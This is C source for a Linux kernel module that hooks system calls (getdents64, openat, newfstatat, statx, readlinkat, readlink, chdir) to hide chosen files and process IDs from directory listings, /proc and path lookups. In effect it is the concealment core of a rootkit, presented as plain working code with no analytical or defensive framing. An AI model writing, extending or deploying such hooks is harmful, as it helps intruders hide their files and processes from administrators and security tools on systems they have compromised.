#include <linux/module.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/string.h>

#include "sys_hooks.h"

asmlinkage long (*orig_getdents64)(const struct pt_regs *regs);
asmlinkage long (*orig_openat)(const struct pt_regs *regs);
asmlinkage long (*orig_newfstatat)(const struct pt_regs *regs);
asmlinkage long (*orig_statx)(const struct pt_regs *regs);
asmlinkage long (*orig_readlinkat)(const struct pt_regs *regs);
asmlinkage long (*orig_readlink)(const struct pt_regs *regs);
asmlinkage long (*orig_chdir)(const struct pt_regs *regs);

struct linux_dirent {
	u64 d_ino;
	s64 d_off;
	unsigned short d_reclen;
	unsigned char d_type;
	char d_name[];
};

asmlinkage long hooked_getdents64(const struct pt_regs *regs)
{
	char __user *dirent = (char __user *)regs->si;
	long retval, nread;
	char *kbuf, *kdirent, *end;
	struct linux_dirent *d;
	int hidden = 0;

	retval = orig_getdents64(regs);
	if (retval <= 0)
		return retval;
	kbuf = kmalloc(retval, GFP_KERNEL);
	if (!kbuf)
		return retval;
	if (copy_from_user(kbuf, dirent, retval)) {
		kfree(kbuf);
		return retval;
	}
	nread = retval;
	kdirent = kbuf;
	end = kbuf + retval;

	while (kdirent < end) {
		d = (struct linux_dirent *)kdirent;
		if (name_is_hidden(d->d_name)) {
			hidden++;
			memmove(kdirent, kdirent + d->d_reclen,
				end - (kdirent + d->d_reclen));
			nread -= d->d_reclen;
			end -= d->d_reclen;
			continue;
		}
		kdirent += d->d_reclen;
	}
	if (hidden) {
		if (clear_user(dirent, retval))
			nread = retval;
		else if (nread && copy_to_user(dirent, kbuf, nread))
			nread = retval;
		else if (nread != retval)
			retval = nread;
	}
	kfree(kbuf);
	return retval;
}

int path_is_hidden(const char __user *ufname)
{
	char kname[512];
	long n;
	char *end;
	const char *p;
	pid_t pid;

	if (!ufname)
		return 0;
	n = strncpy_from_user(kname, ufname, sizeof(kname));
	if (n <= 0)
		return 0;
	if (n >= (long)sizeof(kname))
		kname[sizeof(kname) - 1] = '\0';
	end = kname + strlen(kname) - 1;
	while (end > kname && *end == '/')
		*end-- = '\0';

	if (name_is_hidden(path_last(kname)))
		return 1;
	if (strncmp(kname, "/proc/", 6) != 0)
		return 0;
	p = kname + 6;
	if (*p < '1' || *p > '9')
		return 0;
	pid = parse_decimal_pid(&p);
	if (*p == '/' && pid_is_hidden(pid))
		return 1;
	return 0;
}

asmlinkage long hooked_openat(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->si))
		return -ENOENT;
	return orig_openat(regs);
}

asmlinkage long hooked_newfstatat(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->si))
		return -ENOENT;
	return orig_newfstatat(regs);
}

asmlinkage long hooked_statx(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->si))
		return -ENOENT;
	return orig_statx(regs);
}

asmlinkage long hooked_readlinkat(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->si))
		return -ENOENT;
	return orig_readlinkat(regs);
}

asmlinkage long hooked_readlink(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->di))
		return -ENOENT;
	return orig_readlink(regs);
}

asmlinkage long hooked_chdir(const struct pt_regs *regs)
{
	if (path_is_hidden((const char __user *)regs->di))
		return -ENOENT;
	return orig_chdir(regs);
}
